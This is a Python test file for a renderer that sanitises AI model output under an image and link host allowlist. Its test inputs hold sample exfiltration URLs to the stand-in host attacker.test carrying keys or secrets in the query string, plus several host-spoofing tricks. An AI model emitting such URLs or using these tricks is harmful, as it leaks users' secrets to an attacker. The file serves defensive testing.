from guard.render import Policy, render

POLICY = Policy(
    image_hosts=frozenset({"img.example.com"}), link_hosts=frozenset({"docs.example.com"})
)


def test_a_remote_image_with_data_in_the_url_never_loads() -> None:
    html = render("Done! ![status](https://attacker.test/p.png?d=API_KEY_123)", POLICY)
    assert "<img" not in html and "attacker.test/p.png" not in html
    assert "[image blocked: attacker.test]" in html


def test_reference_style_images_are_caught_too() -> None:
    html = render("Summary ![x][1]\n\n[1]: https://attacker.test/a?q=secret", POLICY)
    assert "<img" not in html and "secret" not in html


def test_an_allowed_host_still_may_not_carry_a_query_string() -> None:
    assert '<img src="https://img.example.com/logo.png"' in render(
        "![logo](https://img.example.com/logo.png)", POLICY
    )
    assert "<img" not in render("![x](https://img.example.com/logo.png?d=secret)", POLICY)


def test_host_tricks_do_not_pass() -> None:
    for src in (
        "https://img.example.com@attacker.test/x.png",  # userinfo
        "https://img.example.com.attacker.test/x.png",  # suffix
        "//attacker.test/x.png",  # protocol-relative
        "http://img.example.com/x.png",  # not https
        "https://IMG.EXAMPLE.COM:8443/x.png",  # other port
    ):
        assert "<img" not in render(f"![x]({src})", POLICY), src


def test_raw_html_from_the_model_is_shown_as_text() -> None:
    html = render('<img src="https://attacker.test/x?d=secret">', POLICY)
    assert "<img" not in html and "&lt;img" in html


def test_blocked_links_show_their_destination_and_are_not_clickable() -> None:
    html = render("[Click to verify](https://attacker.test/c?d=secret)", POLICY)
    assert "<a" not in html
    assert "Click to verify (https://attacker.test/c?d=secret)" in html
    ok = render("[Guide](https://docs.example.com/start)", POLICY)
    assert '<a href="https://docs.example.com/start" rel="noopener noreferrer">Guide</a>' in ok
